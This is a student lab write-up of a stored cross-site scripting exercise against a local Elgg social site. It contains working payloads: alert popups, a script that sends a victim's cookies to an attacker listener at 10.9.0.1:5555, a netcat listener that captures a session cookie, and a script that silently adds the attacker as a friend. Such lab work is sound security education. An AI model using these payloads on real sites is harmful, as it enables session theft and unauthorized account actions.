# Question 1

## Lab Environment Setup

- As the websites for this lab are hosted by the container 10.9.0.5, we mapped them to this IP address by adding the entries to /etc/hosts.

![Image 2](/assets/LOGBOOK7/7_after_setup.png)

- We started docker containers using `docker-compose up -d`.

![Image 3](/assets/LOGBOOK7/7_docker.png)

## Task 1 - Posting a Malicious Message to Display an Alert Window

- The following JavaScript code was added to Samy's profile in 'About me' section using 'Edit HTML' option.

```bash
<script>alert('XSS');</script>
```

- After that, we logged out of Samy's account and logged in as Charlie

- When we searched for Samy's account and viewed it, an alert message with 'XSS' was displayed in the screen.

![Image 5](/assets/LOGBOOK7/7_task1_result.png)

## Task 2 - Posting a Malicious Message to Display Cookies

- We edited Samy's 'About me' section with the foolowing script in order to display user's cookies when it views Samy's profile.

```bash
<script>alert(document.cookie);</script>
```

- We logged out of Samy's and looged in as Charlie again and searched for Samy's account.

- When Charlie views the account, an alert message is displayed with his own cookies.

![Image 7](/assets/LOGBOOK7/7_task2_result.png)

## Task 3 - Stealing Cookies from the Victim’s Machine

- In Task 3 the main goal is for the attacker to steall victim's cookies. Therefore, instead of only displaying user's cookies to himself as an alert message as we did in Task 2, we need to send those cookies to the attacker in a HTTP request.

- In order to do so, we inserted a script in Samy's profile with an `<img>` tag and its `src` attribute pointing to the attacker's machine.

```bash
<script>document.write('<img src="http://10.9.0.1:5555?c=' + escape(document.cookie) + '" >');</script>
```

- When script is executed, browser tries to load the image from the URL specied in `src` and, as a result of that, sends a HTTP GET request to attacker's machine containing the victim's cookies.

???
- We runned the following command in the terminal in order to print the request sent to the attacker.

```bash
$ nc -lknv 5555
``` 

- Logged in as Charlie and viewd Samy's profile. As a result of that, the HTTP GET request that was sent to the attacker containing Charlie's cookies when script was executed was printed in the terminal as we can see in line `GET /?c=Elgg%3D8910hqe2uqdru06fnnemuu2efm HTTP/1.1`.

![Image 9](/assets/LOGBOOK7/7_task3_result.png)

## Task 4 - Becoming the Victim’s Friend

- The objective of this Task was to add Samy as friend to any user that views his profile.

- In order to do that we needed to know what URL is sent to the server when user adds Samy. Therefore, we logged in as Charlie and added Samy as a friend. After that, we inspected the HTTP request that as sent to the browser using 'Developer Tools' to know which URL we should use in our malicious script code.

![Image 11](/assets/LOGBOOK7/7_task4_url.png)

???
- From the code provided to us in the lab guide, we modified the `var sendurl` with our target URL and added `Ajax.withCredentials=false;` in order to prevent browser blocking request because of the Same Origin Policy.

```bash
<script type="text/javascript">
window.onload = function () {
    var Ajax=null;
    var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
    var token="&__elgg_token="+elgg.security.token.__elgg_token;
    var sendurl="/action/friends/add?friend=59" + ts + token; 
    Ajax=new XMLHttpRequest();
    Ajax.open("GET", sendurl, true);
    Ajax.withCredentials=false;
    Ajax.send();
}
</script>
```

- We edited Samy's 'About me' section with code above and logged in as Alice to check if script was working as expected.

- Alice's friend list was initially empty.

![Image 12](/assets/LOGBOOK7/7_task4_initial_friends.png)

- After viewing Samy's profile, Samy was added to Alice's friend list.

![Image 13](/assets/LOGBOOK7/7_task4_view_samy.png)

![Image 14](/assets/LOGBOOK7/7_task4_friends.png)

# Question 2
